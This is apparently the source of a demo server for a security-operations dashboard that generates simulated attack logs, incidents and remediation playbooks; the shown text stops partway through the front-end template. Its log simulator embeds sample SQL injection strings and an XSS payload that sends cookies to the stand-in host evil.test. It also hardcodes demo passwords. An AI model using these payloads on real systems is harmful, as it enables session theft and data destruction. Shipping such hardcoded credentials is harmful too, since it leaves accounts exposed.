"""
SOC Sentinel — Instant Live Demo Server (aiohttp + WebSockets)
Run with: python demo_server.py
Then open: http://localhost:8080
"""

import asyncio
import json
import random
import uuid
from datetime import datetime, timezone
from pathlib import Path

from aiohttp import WSMsgType, web

PORT = 8080

GEO_POOL = [
    {"ip": "185.220.101.45", "country": "Germany", "country_code": "DE", "city": "Frankfurt", "lat": 50.1109, "lng": 8.6821},
    {"ip": "45.155.205.91", "country": "Russia", "country_code": "RU", "city": "Moscow", "lat": 55.7558, "lng": 37.6173},
    {"ip": "103.149.240.18", "country": "China", "country_code": "CN", "city": "Beijing", "lat": 39.9042, "lng": 116.4074},
    {"ip": "198.51.100.77", "country": "United States", "country_code": "US", "city": "Ashburn", "lat": 39.0438, "lng": -77.4874},
    {"ip": "177.54.144.22", "country": "Brazil", "country_code": "BR", "city": "Sao Paulo", "lat": -23.5505, "lng": -46.6333},
    {"ip": "196.201.214.63", "country": "Nigeria", "country_code": "NG", "city": "Lagos", "lat": 6.5244, "lng": 3.3792},
    {"ip": "14.139.82.110", "country": "India", "country_code": "IN", "city": "Mumbai", "lat": 19.076, "lng": 72.8777},
    {"ip": "211.234.109.14", "country": "South Korea", "country_code": "KR", "city": "Seoul", "lat": 37.5665, "lng": 126.978},
    {"ip": "51.158.112.38", "country": "France", "country_code": "FR", "city": "Paris", "lat": 48.8566, "lng": 2.3522},
    {"ip": "203.0.113.54", "country": "Australia", "country_code": "AU", "city": "Sydney", "lat": -33.8688, "lng": 151.2093},
]

PLAYBOOKS = {
    "XSS": {
        "owasp_category": "A03:2021 - Injection (XSS)",
        "mitre_technique": "T1059.007 - JavaScript Execution",
        "summary": "Untrusted user input rendered without contextual output encoding or sanitization.",
        "immediate_steps": [
            "Block or rate-limit offending source IP at the WAF/edge proxy.",
            "Inspect affected endpoint logs for persisted payloads in stored fields.",
            "Invalidate active user sessions if session token exfiltration is suspected.",
        ],
        "long_term_fixes": [
            "Apply strict contextual output encoding in React/templates.",
            "Enforce a strict Content-Security-Policy (CSP) disabling inline script execution.",
            "Mark authentication cookies HttpOnly, Secure, and SameSite=Strict.",
        ],
    },
    "SQLI": {
        "owasp_category": "A03:2021 - Injection (SQLi)",
        "mitre_technique": "T1190 - Exploit Public-Facing Application",
        "summary": "Malicious SQL syntax injected into query parameters or request bodies.",
        "immediate_steps": [
            "Quarantine or block the attacker IP immediately at the firewall/WAF.",
            "Audit database query logs for unauthorized SELECT/UNION/DROP execution.",
            "Rotate database credentials if data exfiltration is confirmed.",
        ],
        "long_term_fixes": [
            "Replace raw string-concatenated SQL with parameterized queries or ORM bindings.",
            "Enforce least-privilege database user permissions per microservice.",
            "Enable WAF SQLi signature rules and strict schema input validation.",
        ],
    },
    "BRUTE_FORCE": {
        "owasp_category": "A07:2021 - Identification and Authentication Failures",
        "mitre_technique": "T1110 - Brute Force",
        "summary": "Repeated authentication failures indicating credential stuffing or password guessing.",
        "immediate_steps": [
            "Temporarily block or throttle the offending source IP.",
            "Check targeted usernames for any subsequent successful login from the same IP.",
            "Force password reset on any compromised accounts.",
        ],
        "long_term_fixes": [
            "Enforce per-IP and per-account rate limiting with exponential backoff.",
            "Require Multi-Factor Authentication (MFA) for all Admin and Analyst logins.",
        ],
    },
    "PORT_SCAN": {
        "owasp_category": "A05:2021 - Security Misconfiguration",
        "mitre_technique": "T1046 - Network Service Discovery",
        "summary": "Automated reconnaissance probing multiple network ports to map exposed services.",
        "immediate_steps": [
            "Drop traffic from the scanning source IP at the network perimeter/security group.",
            "Verify no unintended admin or database ports (5432, 27017, 6379) are publicly reachable.",
        ],
        "long_term_fixes": [
            "Close unused ports and apply default-deny inbound firewall policies.",
            "Restrict administrative interfaces behind VPN or zero-trust bastion hosts.",
        ],
    },
    "ANOMALY_SPIKE": {
        "owasp_category": "A09:2021 - Security Logging and Monitoring Failures",
        "mitre_technique": "T1498 - Network Denial of Service / Volumetric Anomaly",
        "summary": "Sudden statistically significant surge in security events above rolling baseline.",
        "immediate_steps": [
            "Identify top contributing source IPs and dominant attack vector during the spike window.",
            "Engage upstream DDoS / rate-limiting protections on targeted endpoints.",
        ],
        "long_term_fixes": [
            "Configure adaptive rate-limiting and autoscaling thresholds.",
        ],
    },
}


class DemoState:
    def __init__(self):
        self.users = [
            {"id": "u-admin", "username": "admin", "email": "admin@socsentinel.local", "password": "Admin@12345", "role": "ADMIN", "is_active": True},
            {"id": "u-analyst1", "username": "analyst1", "email": "analyst1@socsentinel.local", "password": "Analyst@12345", "role": "ANALYST", "is_active": True},
            {"id": "u-analyst2", "username": "analyst2", "email": "analyst2@socsentinel.local", "password": "Analyst@12345", "role": "ANALYST", "is_active": True},
        ]
        self.rules = [
            {"id": "r-1", "name": "Brute-Force Escalation", "attack_type": "BRUTE_FORCE", "threshold_count": 5, "window_seconds": 60, "severity": "HIGH", "is_enabled": True, "cooldown_seconds": 300},
            {"id": "r-2", "name": "SQL Injection Burst", "attack_type": "SQLI", "threshold_count": 2, "window_seconds": 120, "severity": "CRITICAL", "is_enabled": True, "cooldown_seconds": 300},
            {"id": "r-3", "name": "XSS Probe Pattern", "attack_type": "XSS", "threshold_count": 3, "window_seconds": 120, "severity": "HIGH", "is_enabled": True, "cooldown_seconds": 300},
            {"id": "r-4", "name": "Port Scan Sweep", "attack_type": "PORT_SCAN", "threshold_count": 10, "window_seconds": 30, "severity": "MEDIUM", "is_enabled": True, "cooldown_seconds": 300},
        ]
        self.logs: list[dict] = []
        self.incidents: list[dict] = []
        self.ws_clients: set[web.WebSocketResponse] = set()
        self.sim_mode = "normal"
        self.events_this_min = 0
        self._seed_initial_data()

    def _seed_initial_data(self):
        for _ in range(18):
            self.generate_and_ingest(random.choice(["BRUTE_FORCE", "XSS", "SQLI", "PORT_SCAN"]))

    def make_log(self, attack_type: str, geo_entry: dict | None = None) -> dict:
        g = geo_entry or random.choice(GEO_POOL)
        now = datetime.now(timezone.utc).isoformat()
        if attack_type == "SQLI":
            payload = random.choice(["' UNION SELECT username, password_hash FROM accounts_user --", "1; DROP TABLE users; --", "' OR '1'='1' --"])
            endpoint = "/api/v1/orders/lookup"
            sev = "CRITICAL" if "UNION" in payload or "DROP" in payload else "HIGH"
            method, code, port = "POST", 400, 443
        elif attack_type == "XSS":
            payload = random.choice(['<script>alert("xss")</script>', '<img src=x onerror=fetch("https://evil.test/?c="+document.cookie)>'])
            endpoint = "/api/v1/comments"
            sev = "HIGH" if "cookie" in payload else "MEDIUM"
            method, code, port = "POST", 403, 443
        elif attack_type == "PORT_SCAN":
            port = random.choice([22, 80, 443, 3306, 3389, 5432, 6379, 8080, 27017])
            payload = f"SYN probe detected on TCP port {port}"
            endpoint = f"tcp://{port}"
            sev = "MEDIUM" if port in (22, 5432, 6379, 27017) else "LOW"
            method, code = "TCP", 0
        else:
            payload = f"Failed login attempt for user '{random.choice(['admin', 'root', 'ops_lead'])}'"
            endpoint = "/api/v1/auth/login"
            sev = "MEDIUM"
            method, code, port = "POST", 401, 443

        return {
            "id": str(uuid.uuid4()),
            "event_id": str(uuid.uuid4()),
            "timestamp": now,
            "source_ip": g["ip"],
            "target_endpoint": endpoint,
            "target_port": port,
            "attack_type": attack_type,
            "severity": sev,
            "payload_snippet": payload,
            "http_method": method,
            "status_code": code,
            "geo": {"country": g["country"], "country_code": g["country_code"], "city": g["city"], "lat": g["lat"], "lng": g["lng"]},
            "classified": False,
            "incident_id": None,
        }

    def generate_and_ingest(self, attack_type: str, geo_entry: dict | None = None) -> dict:
        log = self.make_log(attack_type, geo_entry)
        self.logs.insert(0, log)
        self.logs = self.logs[:400]
        self.events_this_min += 1

        # Simple rule evaluation
        matching_rule = next((r for r in self.rules if r["is_enabled"] and r["attack_type"] == attack_type), None)
        if matching_rule:
            recent_same = [l for l in self.logs[:40] if l["source_ip"] == log["source_ip"] and l["attack_type"] == attack_type]
            if len(recent_same) >= min(matching_rule["threshold_count"], 3):
                existing = next(
                    (i for i in self.incidents if i["source_ip"] == log["source_ip"] and i["attack_type"] == attack_type and i["status"] != "RESOLVED"),
                    None,
                )
                if existing:
                    existing["event_count"] += 1
                    existing["correlated_logs"].insert(0, log)
                    existing["correlated_logs"] = existing["correlated_logs"][:15]
                    log["classified"] = True
                    log["incident_id"] = existing["id"]
                else:
                    inc_id = str(uuid.uuid4())
                    inc = {
                        "id": inc_id,
                        "title": f"{matching_rule['name']} from {log['source_ip']}",
                        "description": f"Rule '{matching_rule['name']}' triggered from {log['source_ip']} ({log['geo']['city']}, {log['geo']['country']}).",
                        "attack_type": attack_type,
                        "severity": matching_rule["severity"],
                        "status": "OPEN",
                        "source_ip": log["source_ip"],
                        "assigned_to": None,
                        "assigned_to_username": None,
                        "event_count": len(recent_same),
                        "detected_at": log["timestamp"],
                        "acknowledged_at": None,
                        "resolved_at": None,
                        "resolution_notes": "",
                        "remediation": PLAYBOOKS.get(attack_type),
                        "correlated_logs": [log],
                        "audit_logs": [
                            {"action": "CREATED", "actor_username": "system", "created_at": log["timestamp"], "details": {"rule": matching_rule["name"]}}
                        ],
                    }
                    self.incidents.insert(0, inc)
                    log["classified"] = True
                    log["incident_id"] = inc_id
        return log

    def summary(self) -> dict:
        open_c = sum(1 for i in self.incidents if i["status"] == "OPEN")
        prog_c = sum(1 for i in self.incidents if i["status"] == "IN_PROGRESS")
        res_c = sum(1 for i in self.incidents if i["status"] == "RESOLVED")
        sev_b = {"CRITICAL": 0, "HIGH": 0, "MEDIUM": 0, "LOW": 0}
        for i in self.incidents:
            sev_b[i["severity"]] = sev_b.get(i["severity"], 0) + 1
        return {
            "active_incidents": open_c + prog_c,
            "open_incidents": open_c,
            "in_progress_incidents": prog_c,
            "resolved_incidents": res_c,
            "total_incidents": len(self.incidents),
            "events_per_minute": max(self.events_this_min, 12),
            "total_logs": len(self.logs),
            "mttd_seconds": 1.4,
            "mttr_seconds": 42.5 if res_c else 0.0,
            "severity_breakdown": sev_b,
        }


STATE = DemoState()


async def broadcast(event: str, data: dict):
    msg = json.dumps({"event": event, "data": data})
    dead = []
    for ws in STATE.ws_clients:
        try:
            await ws.send_str(msg)
        except Exception:
            dead.append(ws)
    for ws in dead:
        STATE.ws_clients.discard(ws)


async def simulator_loop(app):
    try:
        while True:
            if STATE.sim_mode != "idle":
                count = 6 if STATE.sim_mode == "spike" else 1
                g = random.choice(GEO_POOL) if STATE.sim_mode == "spike" else None
                for _ in range(count):
                    at = random.choice(["BRUTE_FORCE", "SQLI", "XSS", "PORT_SCAN"])
                    log = STATE.generate_and_ingest(at, g)
                    await broadcast("log.new", log)
                await broadcast("metrics.tick", STATE.summary())
            await asyncio.sleep(1.2 if STATE.sim_mode == "spike" else 2.2)
    except asyncio.CancelledError:
        pass


HTML_PAGE = """<!doctype html>
<html lang="en" class="dark">
<head>
  <meta charset="UTF-8" />
  <meta name="viewport" content="width=device-width, initial-scale=1.0" />
  <title>SOC Sentinel — Micro-SOC Command Center</title>
  <script src="https://cdn.tailwindcss.com"></script>
</head>
<body class="bg-slate-950 text-slate-100 antialiased">
<div id="app"></div>
<script>
const state = {
  user: null,
  tab: "overview",
  selectedIncidentId: null,
  summary: null,
  logs: [],
  incidents: [],
  rules: [],
  users: [],
  simMode: "normal",
  spikeAlert: null,
  streaming: true,
  wsConnected: false,
  logFilterType: "",
  logFilterSev: "",
  logSearch: "",
  incFilterStatus: "",
};

async function api(path, opts = {}) {
  const res = await fetch("/api/v1" + path, {
    headers: { "Content-Type": "application/json", "X-Demo-User": state.user?.username || "" },
    ...opts,
  });
  if (!res.ok) {
    const err = await res.json().catch(() => ({}));
    throw new Error(err.detail || "Request failed");
  }
  return res.json();
}

function sevBadge(sev) {
  const map = {
    CRITICAL: "border-rose-500/40 bg-rose-500/15 text-rose-300",
    HIGH: "border-orange-500/40 bg-orange-500/15 text-orange-300",
    MEDIUM: "border-amber-500/40 bg-amber-500/15 text-amber-300",
    LOW: "border-sky-500/40 bg-sky-500/15 text-sky-300",
  };
  return `<span class="inline-flex rounded-md border px-2 py-0.5 text-[11px] font-semibold ${map[sev] || map.MEDIUM}">${sev}</span>`;
}

function statusPill(st) {
  const map = {
    OPEN: "border-rose-500/40 bg-rose-500/15 text-rose-300",
    IN_PROGRESS: "border-amber-500/40 bg-amber-500/15 text-amber-300",
    RESOLVED: "border-emerald-500/40 bg-emerald-500/15 text-emerald-300",
  };
  const label = { OPEN: "Open", IN_PROGRESS: "In Progress", RESOLVED: "Resolved" }[st] || st;
  return `<span class="inline-flex rounded-full border px-2.5 py-0.5 text-xs font-medium ${map[st] || map.OPEN}">${label}</span>`;
}

async function login(username, password) {
  const data = await api("/auth/login", { method: "POST", body: JSON.stringify({ username, password }) });
  state.user = data.user;
  connectWS();
  await refreshAll();
  render();
}

async function refreshAll() {
  if (!state.user) return;
  const [sum, logs, incs, rules, users] = await Promise.all([
    api("/analytics/summary"),
    api("/logs"),
    api("/incidents"),
    api("/admin/rules"),
    api("/admin/users"),
  ]);
  state.summary = sum;
  state.logs = logs.results;
  state.incidents = incs.results;
  state.rules = rules;
  state.users = users;
}

function connectWS() {
  const proto = location.protocol === "https:" ? "wss:" : "ws:";
  const ws = new WebSocket(`${proto}//${location.host}/ws/soc/`);
  ws.onopen = () => { state.wsConnected = true; render(); };
  ws.onclose = () => { state.wsConnected = false; setTimeout(connectWS, 2500); render(); };
  ws.onmessage = (e) => {
    const msg = JSON.parse(e.data);
    if (msg.event === "log.new" && state.streaming) {
      state.logs.unshift(msg.data);
      state.logs = state.logs.slice(0, 100);
      if (state.tab === "logs" || state.tab === "overview") render();
    } else if (msg.event === "metrics.tick") {
      state.summary = msg.data;
      api("/incidents").then((r) => { state.incidents = r.results; render(); });
    } else if (msg.event === "anomaly.spike") {
      state.spikeAlert = msg.data;
      render();
    }
  };
}

function renderLogin() {
  return `
  <div class="flex min-h-screen items-center justify-center bg-slate-950 px-4">
    <div class="w-full max-w-md rounded-2xl border border-slate-800 bg-slate-900/80 p-8 shadow-2xl">
      <div class="mb-6 flex items-center gap-3">
        <div class="flex h-11 w-11 items-center justify-center rounded-xl bg-cyan-500/15 text-cyan-400 font-bold text-lg">S</div>
        <div>
          <h1 class="text-xl font-bold text-slate-100">SOC Sentinel</h1>
          <p class="text-xs text-slate-400">Real-Time Micro-SOC Command Center</p>
        </div>
      </div>
      <form id="login-form" class="space-y-4">
        <div>
          <label class="mb-1.5 block text-xs font-medium text-slate-300">Username</label>
          <input id="login-user" value="admin" class="w-full rounded-lg border border-slate-700 bg-slate-950 px-3.5 py-2.5 text-sm text-slate-100 outline-none focus:border-cyan-500" />
        </div>
        <div>
          <label class="mb-1.5 block text-xs font-medium text-slate-300">Password</label>
          <input id="login-pass" type="password" value="Admin@12345" class="w-full rounded-lg border border-slate-700 bg-slate-950 px-3.5 py-2.5 text-sm text-slate-100 outline-none focus:border-cyan-500" />
        </div>
        <button type="submit" class="w-full rounded-lg bg-cyan-500 py-2.5 text-sm font-semibold text-slate-950 hover:bg-cyan-400">Sign In to SOC</button>
      </form>
      <div class="mt-6 border-t border-slate-800 pt-4">
        <div class="mb-2 text-[11px] font-medium uppercase tracking-wider text-slate-500">Quick Demo Sign-In</div>
        <div class="grid grid-cols-2 gap-2">
          <button onclick="login('admin','Admin@12345')" class="rounded-lg border border-slate-700 bg-slate-950/60 px-3 py-2 text-left text-xs hover:border-cyan-500/50">
            <div class="font-semibold text-purple-300">Admin</div>
            <div class="text-slate-400">admin</div>
          </button>
          <button onclick="login('analyst1','Analyst@12345')" class="rounded-lg border border-slate-700 bg-slate-950/60 px-3 py-2 text-left text-xs hover:border-cyan-500/50">
            <div class="font-semibold text-cyan-300">Analyst</div>
            <div class="text-slate-400">analyst1</div>
          </button>
        </div>
      </div>
    </div>
  </div>`;
}

function renderOverview() {
  const s = state.summary || { active_incidents: 0, open_incidents: 0, in_progress_incidents: 0, resolved_incidents: 0, events_per_minute: 0, total_logs: 0, mttd_seconds: 1.4, mttr_seconds: 0, severity_breakdown: {} };
  const sb = s.severity_breakdown || {};
  const totalInc = (sb.CRITICAL||0)+(sb.HIGH||0)+(sb.MEDIUM||0)+(sb.LOW||0);

  // Geo aggregation
  const geoMap = {};
  state.logs.forEach((l) => {
    if (!l.geo) return;
    const k = l.geo.city;
    if (!geoMap[k]) geoMap[k] = { ...l.geo, count: 0 };
    geoMap[k].count += 1;
  });
  const geos = Object.values(geoMap).sort((a,b) => b.count - a.count);
  const maxGeo = Math.max(1, ...geos.map(g => g.count));

  // Top IPs
  const ipMap = {};
  state.logs.forEach((l) => {
    if (!ipMap[l.source_ip]) ipMap[l.source_ip] = { ip: l.source_ip, count: 0, geo: l.geo };
    ipMap[l.source_ip].count += 1;
  });
  const topIps = Object.values(ipMap).sort((a,b) => b.count - a.count).slice(0, 6);

  return `
  <div class="space-y-6">
    <div class="flex flex-wrap items-center justify-between gap-4">
      <div>
        <h1 class="text-xl font-semibold text-slate-100">SOC Operations Overview</h1>
        <p class="text-sm text-slate-400">Real-time threat intelligence, correlation metrics, and incident response KPIs.</p>
      </div>
      ${state.user.role === "ADMIN" ? `<button onclick="triggerBurst()" class="rounded-lg bg-rose-500 px-3.5 py-2 text-xs font-semibold text-white hover:bg-rose-400">🔥 Trigger Attack Burst</button>` : ""}
    </div>

    <div class="grid gap-4 sm:grid-cols-2 lg:grid-cols-4">
      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-4"><div class="text-xs text-slate-400">Active Incidents</div><div class="mt-2 text-2xl font-bold text-rose-400">${s.active_incidents}</div><div class="mt-1 text-xs text-slate-500">${s.open_incidents} open / ${s.in_progress_incidents} in progress</div></div>
      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-4"><div class="text-xs text-slate-400">Events / Min</div><div class="mt-2 text-2xl font-bold text-cyan-400">${s.events_per_minute}</div><div class="mt-1 text-xs text-slate-500">${s.total_logs} total logs</div></div>
      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-4"><div class="text-xs text-slate-400">Mean Time to Detect</div><div class="mt-2 text-2xl font-bold text-amber-400">${s.mttd_seconds}s</div><div class="mt-1 text-xs text-slate-500">Rule engine + triage</div></div>
      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-4"><div class="text-xs text-slate-400">Mean Time to Resolve</div><div class="mt-2 text-2xl font-bold text-emerald-400">${s.mttr_seconds ? s.mttr_seconds+"s" : "—"}</div><div class="mt-1 text-xs text-slate-500">${s.resolved_incidents} resolved</div></div>
    </div>

    <div class="grid gap-6 lg:grid-cols-3">
      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-5 lg:col-span-2">
        <h2 class="mb-3 text-sm font-semibold text-slate-200">Geo-Mapped Attack Origins</h2>
        <div class="overflow-hidden rounded-lg border border-slate-800 bg-slate-950/90">
          <svg viewBox="0 0 800 360" class="h-60 w-full">
            <g fill="#1e293b" stroke="#334155" stroke-width="0.8">
              <path d="M 85 65 L 220 55 L 250 115 L 210 170 L 165 185 L 125 145 Z" />
              <path d="M 215 195 L 285 215 L 270 305 L 235 340 L 210 275 Z" />
              <path d="M 370 65 L 460 55 L 475 115 L 405 125 L 375 100 Z" />
              <path d="M 375 135 L 465 135 L 495 210 L 445 305 L 400 265 L 365 185 Z" />
              <path d="M 465 55 L 690 60 L 710 155 L 615 195 L 520 175 L 475 120 Z" />
              <path d="M 635 245 L 725 245 L 735 305 L 650 310 Z" />
            </g>
            ${geos.map((g) => {
              const x = ((g.lng + 180) / 360) * 800;
              const y = ((90 - g.lat) / 180) * 360;
              const r = 4 + (g.count / maxGeo) * 10;
              const color = g.count / maxGeo > 0.65 ? "#f43f5e" : "#22d3ee";
              return `<g><circle cx="${x}" cy="${y}" r="${r*1.8}" fill="${color}" opacity="0.2"/><circle cx="${x}" cy="${y}" r="${r}" fill="${color}" stroke="#020617" stroke-width="1.5"><title>${g.city}, ${g.country}: ${g.count}</title></circle></g>`;
            }).join("")}
          </svg>
        </div>
        <div class="mt-3 flex flex-wrap gap-2">
          ${geos.slice(0,6).map(g => `<span class="rounded border border-slate-800 bg-slate-950 px-2 py-1 text-xs text-slate-300"><strong class="text-cyan-300">${g.country_code}</strong> ${g.city}: ${g.count}</span>`).join("")}
        </div>
      </div>

      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-5">
        <h2 class="mb-3 text-sm font-semibold text-slate-200">Incident Severity Split (${totalInc})</h2>
        <div class="space-y-3 text-xs">
          ${["CRITICAL","HIGH","MEDIUM","LOW"].map(k => {
            const c = sb[k] || 0;
            const pct = totalInc ? Math.round((c / totalInc) * 100) : 0;
            const bar = {CRITICAL:"bg-rose-500",HIGH:"bg-orange-500",MEDIUM:"bg-amber-500",LOW:"bg-sky-500"}[k];
            return `<div><div class="mb-1 flex justify-between"><span class="text-slate-300">${k}</span><span class="font-mono text-slate-400">${c} (${pct}%)</span></div><div class="h-2 rounded-full bg-slate-800"><div class="h-2 rounded-full ${bar}" style="width:${pct}%"></div></div></div>`;
          }).join("")}
        </div>
        <h2 class="mb-2 mt-6 text-sm font-semibold text-slate-200">Top Attacker IPs</h2>
        <div class="space-y-2">
          ${topIps.map(ip => `<div class="flex items-center justify-between rounded-lg border border-slate-800 bg-slate-950/60 px-3 py-1.5 text-xs"><span class="font-mono text-slate-200">${ip.ip} <span class="text-slate-500">(${ip.geo?.country_code||"XX"})</span></span><span class="font-mono font-semibold text-rose-300">${ip.count}</span></div>`).join("")}
        </div>
      </div>
    </div>

    <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-5">
      <div class="mb-3 flex items-center justify-between">
        <h2 class="text-sm font-semibold text-slate-200">Recent Incidents</h2>
        <button onclick="setTab('incidents')" class="text-xs text-cyan-400 hover:underline">View all</button>
      </div>
      <div class="space-y-2">
        ${state.incidents.slice(0,5).map(inc => `
          <div onclick="openIncident('${inc.id}')" class="flex cursor-pointer items-center justify-between rounded-lg border border-slate-800 bg-slate-950/50 px-3 py-2.5 text-xs hover:border-cyan-500/40">
            <div><div class="font-medium text-slate-200">${inc.title}</div><div class="text-[11px] text-slate-500">${inc.source_ip} • ${inc.event_count} events</div></div>
            <div class="flex items-center gap-2">${sevBadge(inc.severity)} ${statusPill(inc.status)}</div>
          </div>`).join("")}
      </div>
    </div>
  </div>`;
}

function renderLogs() {
  const filtered = state.logs.filter((l) => {
    if (state.logFilterType && l.attack_type !== state.logFilterType) return false;
    if (state.logFilterSev && l.severity !== state.logFilterSev) return false;
    if (state.logSearch && !`${l.source_ip} ${l.target_endpoint} ${l.payload_snippet}`.toLowerCase().includes(state.logSearch.toLowerCase())) return false;
    return true;
  });
  return `
  <div class="space-y-5">
    <div class="flex flex-wrap items-center justify-between gap-4">
      <div><h1 class="text-xl font-semibold text-slate-100">Live Attack Log Stream</h1><p class="text-sm text-slate-400">Real-time streaming events (${filtered.length} shown).</p></div>
      <button onclick="state.streaming=!state.streaming;render()" class="rounded-lg border px-3 py-2 text-xs font-medium ${state.streaming ? "border-emerald-500/40 bg-emerald-500/15 text-emerald-300" : "border-slate-700 bg-slate-900 text-slate-300"}">${state.streaming ? "⏸ Streaming Live" : "▶ Stream Paused"}</button>
    </div>
    <div class="flex flex-wrap gap-3 rounded-xl border border-slate-800 bg-slate-900/60 p-3 text-xs">
      <input oninput="state.logSearch=this.value;render()" value="${state.logSearch}" placeholder="Search IP, endpoint, payload..." class="min-w-[200px] flex-1 rounded-lg border border-slate-700 bg-slate-950 px-3 py-1.5 text-slate-100" />
      <select onchange="state.logFilterType=this.value;render()" class="rounded-lg border border-slate-700 bg-slate-950 px-3 py-1.5 text-slate-200">
        <option value="">All Attack Types</option>
        <option value="BRUTE_FORCE" ${state.logFilterType==="BRUTE_FORCE"?"selected":""}>Brute Force</option>
        <option value="SQLI" ${state.logFilterType==="SQLI"?"selected":""}>SQL Injection</option>
        <option value="XSS" ${state.logFilterType==="XSS"?"selected":""}>XSS</option>
        <option value="PORT_SCAN" ${state.logFilterType==="PORT_SCAN"?"selected":""}>Port Scan</option>
      </select>
      <select onchange="state.logFilterSev=this.value;render()" class="rounded-lg border border-slate-700 bg-slate-950 px-3 py-1.5 text-slate-200">
        <option value="">All Severities</option>
        <option value="CRITICAL" ${state.logFilterSev==="CRITICAL"?"selected":""}>Critical</option>
        <option value="HIGH" ${state.logFilterSev==="HIGH"?"selected":""}>High</option>
        <option value="MEDIUM" ${state.logFilterSev==="MEDIUM"?"selected":""}>Medium</option>
        <option value="LOW" ${state.logFilterSev==="LOW"?"selected":""}>Low</option>
      </select>
    </div>
    <div class="overflow-x-auto rounded-xl border border-slate-800 bg-slate-900/60">
      <table class="w-full text-left text-xs">
        <thead class="border-b border-slate-800 bg-slate-900 text-slate-400">
          <tr><th class="px-4 py-3">Time</th><th class="px-4 py-3">Source IP</th><th class="px-4 py-3">Type</th><th class="px-4 py-3">Severity</th><th class="px-4 py-3">Target</th><th class="px-4 py-3">Payload</th></tr>
        </thead>
        <tbody class="divide-y divide-slate-800/70">
          ${filtered.slice(0, 40).map(l => `
            <tr class="hover:bg-slate-800/30">
              <td class="whitespace-nowrap px-4 py-2 font-mono text-slate-400">${new Date(l.timestamp).toLocaleTimeString()}</td>
              <td class="whitespace-nowrap px-4 py-2 font-mono text-slate-200">${l.source_ip} <span class="text-slate-500">[${l.geo?.country_code||"XX"}]</span></td>
              <td class="whitespace-nowrap px-4 py-2 font-medium text-cyan-300">${l.attack_type}</td>
              <td class="whitespace-nowrap px-4 py-2">${sevBadge(l.severity)}</td>
              <td class="whitespace-nowrap px-4 py-2 font-mono text-slate-300">${l.http_method} ${l.target_endpoint}</td>
              <td class="max-w-xs truncate px-4 py-2 font-mono text-slate-400">${l.payload_snippet.replace(/</g,"&lt;")}</td>
            </tr>`).join("")}
        </tbody>
      </table>
    </div>
  </div>`;
}

function renderIncidents() {
  if (state.selectedIncidentId) {
    const inc = state.incidents.find(i => i.id === state.selectedIncidentId);
    if (inc) return renderIncidentDetail(inc);
  }
  const filtered = state.incidents.filter(i => !state.incFilterStatus || i.status === state.incFilterStatus);
  return `
  <div class="space-y-5">
    <div class="flex flex-wrap items-center justify-between gap-4">
      <div><h1 class="text-xl font-semibold text-slate-100">Incident Queue</h1><p class="text-sm text-slate-400">Triage correlated incidents through Open → In Progress → Resolved.</p></div>
      <div class="flex rounded-lg border border-slate-800 bg-slate-900 p-1 text-xs">
        ${[["","All"],["OPEN","Open"],["IN_PROGRESS","In Progress"],["RESOLVED","Resolved"]].map(([val,lbl]) => `
          <button onclick="state.incFilterStatus='${val}';render()" class="rounded-md px-3 py-1 font-medium ${state.incFilterStatus===val?"bg-cyan-500/20 text-cyan-300":"text-slate-400"}">${lbl}</button>
        `).join("")}
      </div>
    </div>
    <div class="overflow-x-auto rounded-xl border border-slate-800 bg-slate-900/60">
      <table class="w-full text-left text-xs">
        <thead class="border-b border-slate-800 bg-slate-900 text-slate-400">
          <tr><th class="px-4 py-3">Incident</th><th class="px-4 py-3">Type</th><th class="px-4 py-3">Severity</th><th class="px-4 py-3">Status</th><th class="px-4 py-3">Events</th><th class="px-4 py-3">Assignee</th><th class="px-4 py-3 text-right">Action</th></tr>
        </thead>
        <tbody class="divide-y divide-slate-800/70">
          ${filtered.map(inc => `
            <tr class="hover:bg-slate-800/30">
              <td class="px-4 py-3"><button onclick="openIncident('${inc.id}')" class="font-medium text-slate-100 hover:text-cyan-300">${inc.title}</button></td>
              <td class="px-4 py-3 font-medium text-cyan-300">${inc.attack_type}</td>
              <td class="px-4 py-3">${sevBadge(inc.severity)}</td>
              <td class="px-4 py-3">${statusPill(inc.status)}</td>
              <td class="px-4 py-3 font-mono">${inc.event_count}</td>
              <td class="px-4 py-3 text-slate-300">${inc.assigned_to_username || "<span class='text-slate-500'>Unassigned</span>"}</td>
              <td class="px-4 py-3 text-right">
                ${inc.status==="OPEN" ? `<button onclick="claimIncident('${inc.id}')" class="rounded border border-cyan-500/40 bg-cyan-500/15 px-2.5 py-1 text-cyan-300">Claim</button>` : `<button onclick="openIncident('${inc.id}')" class="text-cyan-400 hover:underline">Inspect</button>`}
              </td>
            </tr>`).join("")}
        </tbody>
      </table>
    </div>
  </div>`;
}

function renderIncidentDetail(inc) {
  const pb = inc.remediation;
  return `
  <div class="space-y-6">
    <div class="flex flex-wrap items-start justify-between gap-4">
      <div>
        <button onclick="state.selectedIncidentId=null;render()" class="mb-1 text-xs text-cyan-400 hover:underline">← Back to Incident Queue</button>
        <h1 class="text-xl font-semibold text-slate-100">${inc.title}</h1>
        <p class="text-sm text-slate-400">${inc.description}</p>
      </div>
      <div class="flex items-center gap-2">
        ${sevBadge(inc.severity)} ${statusPill(inc.status)}
        ${inc.status==="OPEN" ? `<button onclick="claimIncident('${inc.id}')" class="rounded-lg bg-cyan-500 px-3 py-1.5 text-xs font-semibold text-slate-950">Claim Incident</button>` : ""}
      </div>
    </div>

    <div class="grid gap-6 lg:grid-cols-2">
      <div class="rounded-xl border border-slate-800 bg-slate-900/60 p-5 text-xs space-y-3">
        <h2 class="text-sm font-semibold text-emerald-300">Automated Remediation Playbook</h2>
        ${pb ? `
          <div class="flex flex-wrap gap-2">
            <span class="rounded border border-cyan-500/30 bg-cyan-500/10 px-2 py-0.5 text-cyan-300">${pb.owasp_category}</span>
            <span class="rounded border border-purple-500/30 bg-purple-500/10 px-2 py-0.5 text-purple-300">${pb.mitre_technique}</span>
          </div>
          <p class="text-slate-300">${pb.summary}</p>
          <div><div class="font-semibold text-slate-200 mb-1">Immediate Containment</div><ul class="list-disc list-inside text-slate-400 space-y-1">${pb.immediate_steps.map(s=>`<li>${s}</li>`).join("")}</ul></div>
